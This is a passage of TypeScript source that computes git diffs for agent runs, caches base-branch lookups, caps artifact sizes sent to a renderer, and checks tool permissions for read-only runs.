  if (branch && (branch === ref || `origin/${branch}` === ref)) return baselineCommit;
  const mb = await runGitAsync(['merge-base', 'HEAD', ref], cwd);
  const mergeBase = mb.exitCode === 0 ? mb.stdout.trim() : '';
  if (!mergeBase) return baselineCommit;
  const moved = await runGitAsync(['merge-base', '--is-ancestor', baselineCommit, mergeBase], cwd);
  return moved.exitCode === 0 ? mergeBase : baselineCommit;
}

/// Which ref a folder's base resolved to, kept a minute: a diff is taken
/// after every step, and the answer (up to seven git calls) rarely changes.
const baseRefCache = new Map<string, { ref: string | null; at: number }>();
const BASE_REF_CACHE_MS = 60_000;
/// Where a diff starts, by folder, baseline and the tips it was worked out
/// from: a new commit on either side is a new key, so it can't go stale.
const diffBaseCache = new Map<string, string>();
/// Entries either cache keeps: one per folder a run diffs, with room to spare.
const DIFF_CACHE_MAX = 256;

/// Set `key`, keeping `cache` to `max` entries by dropping the oldest set.
function remember<V>(cache: Map<string, V>, key: string, value: V, max: number): void {
  cache.delete(key);
  cache.set(key, value);
  while (cache.size > max) cache.delete(cache.keys().next().value as string);
}

/// The base branch as a ref `merge-base` accepts: the run's own base when it
/// recorded one, else the remote default, else a local main/master.
async function resolveBaseRef(cwd: string, baseBranch?: string): Promise<string | null> {
  const key = `${cwd}\0${baseBranch ?? ''}`;
  const cached = baseRefCache.get(key);
  if (cached && Date.now() - cached.at < BASE_REF_CACHE_MS) return cached.ref;
  const ref = await findBaseRef(cwd, baseBranch);
  remember(baseRefCache, key, { ref, at: Date.now() }, DIFF_CACHE_MAX);
  return ref;
}

async function findBaseRef(cwd: string, baseBranch?: string): Promise<string | null> {
  const candidates: string[] = [];
  if (baseBranch) candidates.push(`origin/${baseBranch}`, baseBranch);
  const head = await runGitAsync(['rev-parse', '--abbrev-ref', 'origin/HEAD'], cwd);
  const originHead = head.exitCode === 0 ? head.stdout.trim() : '';
  if (originHead && originHead !== 'origin/HEAD') candidates.push(originHead);
  candidates.push('origin/main', 'origin/master', 'main', 'master');
  for (const ref of candidates) {
    const ok = await runGitAsync(['rev-parse', '--verify', '--quiet', `${ref}^{commit}`], cwd);
    if (ok.exitCode === 0) return ref;
  }
  return null;
}

/// Compute the actual git diff between the run's baseline commit and the
/// current working tree state in its cwd. Includes:
///   - tracked changes (committed + uncommitted) via `git diff <commit>`
///   - newly created files (which `git diff` would otherwise skip
///     because they're untracked), surfaced as `new file` diff blocks
/// Returns `null` when the cwd isn't a git repo or the tracked-diff
/// command fails — callers should fall back to the model's `<output>`
/// text. Returns an empty string when the working tree matches the
/// baseline exactly.
async function computeRunDiff(cwd: string, baselineCommit: string, baseBranch?: string): Promise<string | null> {
  const from = await effectiveDiffBase(cwd, baselineCommit, baseBranch);
  // Tracked changes: working tree vs baseline. Catches edits, deletes,
  // and any new files that have already been `git add`-ed or committed.
  const tracked = await runGitAsync(['diff', '--no-color', '--no-ext-diff', from], cwd);
  if (tracked.exitCode !== 0) return null;

  // Untracked files: things the model created via Write/Edit without
  // staging. `git diff` skips these entirely, so we generate "new file"
  // diff blocks for each one using `git diff --no-index /dev/null …`
  // and concatenate. `--exclude-standard` respects .gitignore so build
  // artifacts and node_modules don't show up.
  const untrackedList = await runGitAsync(['ls-files', '--others', '--exclude-standard'], cwd);
  const untrackedPaths =
    untrackedList.exitCode === 0
      ? untrackedList.stdout.split('\n').map((s) => s.trim()).filter(Boolean)
      : [];

  const UNTRACKED_DIFF_MAX = 50;
  const newFileBlocks: string[] = [];
  for (const p of untrackedPaths.slice(0, UNTRACKED_DIFF_MAX)) {
    if (isNoisyPath(p)) continue;
    // Synthesized rather than spawned: one `git diff --no-index` per new file
    // cost up to 50 blocking subprocesses on the step-advance path.
    let text: string;
    try {
      const abs = join(cwd, p);
      const sizeBytes = statSync(abs).size;
      // A file skipped here used to just vanish from the diff with no trace —
      // the same silent-drop shape as the oversize-publish bug fixed
      // elsewhere in this release. Leave a marker instead of `continue`ing
      // straight past it, so a reviewer sees that something was left out.
      if (sizeBytes > 512 * 1024) {
        newFileBlocks.push(`\ndiff --git a/${p} b/${p}\nnew file: ${p} — not shown (${sizeBytes} bytes).\n`);
        continue;
      }
      text = readFileSync(abs, 'utf-8');
      if (text.includes('\0')) {
        newFileBlocks.push(`\ndiff --git a/${p} b/${p}\nnew file: ${p} — not shown (binary).\n`);
        continue;
      }
    } catch {
      continue;
    }
    const lines = text.split('\n');
    // A trailing '\n' splits into a final empty element — drop it. Its
    // absence means the file itself has no trailing newline, which the
    // marker below records the way a real `git diff` would.
    const noTrailingNewline = lines[lines.length - 1] !== '';
    if (!noTrailingNewline) lines.pop();
    if (lines.length === 0) {
      newFileBlocks.push(`\ndiff --git a/${p} b/${p}\nnew file: ${p} — empty file.\n`);
      continue;
    }
    const body = lines.map((l) => `+${l}`).join('\n') + (noTrailingNewline ? '\n\\ No newline at end of file\n' : '\n');
    newFileBlocks.push(
      `diff --git a/${p} b/${p}\nnew file mode 100644\n--- /dev/null\n+++ b/${p}\n@@ -0,0 +1,${lines.length} @@\n${body}`,
    );
  }
  if (untrackedPaths.length > UNTRACKED_DIFF_MAX) {
    newFileBlocks.push(`\n… ${untrackedPaths.length - UNTRACKED_DIFF_MAX} more untracked files not shown.\n`);
  }

  const combined = [tracked.stdout, ...newFileBlocks].filter(Boolean).join('');
  return filterNoiseFromDiff(combined).diff;
}

/// Largest artifact body sent to the renderer. A diff taken across many
/// worktrees can reach tens of MB (one generated data file was 519k lines);
/// every run update cloned it over IPC and the run pane re-split it, which
/// froze the window. The full body stays here, on disk and in step inputs.
export const RENDERER_ARTIFACT_MAX = 2 * 1024 * 1024;

/// Most artifact text one run update carries in all. The per-artifact cap
/// alone let a run with many large artifacts (each attempt keeps its own)
/// clone N × 2 MiB on every update. Past it, a body is only the marker.
export const RENDERER_RUN_ARTIFACTS_MAX = 8 * 1024 * 1024;

function capArtifact(a: FlowArtifact, limit = RENDERER_ARTIFACT_MAX): FlowArtifact {
  if (a.body.length <= limit) return a;
  const dropped = a.body.length - limit;
  return {
    ...a,
    body:
      a.body.slice(0, limit) +
      `${limit > 0 ? '\n\n' : ''}[…${dropped.toLocaleString()} more characters not shown — too large to display]\n`,
  };
}

/// A copy of `run` safe to post to the renderer: artifact bodies capped,
/// each and in total, so oversized ones can't stall the window. The budget
/// goes first to what the run pane shows (each step's latest successful
/// attempt, newest first), then the named artifacts, then older attempts. An artifact
/// shared between an attempt and the map is charged once.
export function forRenderer(run: FlowRun): FlowRun {
  let budget = RENDERER_RUN_ARTIFACTS_MAX;
  const capped = new Map<FlowArtifact, FlowArtifact>();
  const cap = (a: FlowArtifact): FlowArtifact => {
    let c = capped.get(a);
    if (!c) {
      const limit = Math.min(RENDERER_ARTIFACT_MAX, budget);
      c = capArtifact(a, limit);
      budget -= Math.min(a.body.length, limit);
      capped.set(a, c);
    }
    return c;
  };
  const shownSteps = new Set<string>();
  for (let i = run.attempts.length - 1; i >= 0; i--) {
    const at = run.attempts[i];
    if (!at.artifact || at.outcome !== 'success' || shownSteps.has(at.stepId)) continue;
    shownSteps.add(at.stepId);
    cap(at.artifact);
  }
  const artifacts: Record<string, FlowArtifact> = {};
  for (const [name, a] of Object.entries(run.artifacts)) artifacts[name] = cap(a);
  const attempts = run.attempts.map((at) => (at.artifact ? { ...at, artifact: cap(at.artifact) } : at));
  return structuredClone({ ...run, artifacts, attempts });
}

// Public alias used by main/index.ts — keeps a single import name whether
// callers want the type or the constructor.
export { FlowRuntimeImpl as FlowRuntime };

/// Whether a step's tools let it run `git fetch`: the whole shell, all of
/// git, or a `git fetch` prefix.
export function grantsGitFetch(tools: readonly string[]): boolean {
  return tools.some((t) => t === 'Bash' || t === 'Bash(git:*)' || t.startsWith('Bash(git fetch'));
}

/// What a reader's run (`FlowRun.readsOnly`) may do with a call that comes
/// to the check: a shell line only when it reads inside its folders, and a
/// file edit only inside its own files folder.
export function readerAllows(tool: string, input: unknown, projectPath: string, roots: string[], ownDir: string | null, opts?: ReadOptions): boolean {
  if (tool === 'Bash') return readsOnlyWithin('Bash', input, projectPath, roots, opts);
  return !!ownDir && writesOnlyIn(tool, input, ownDir);
}
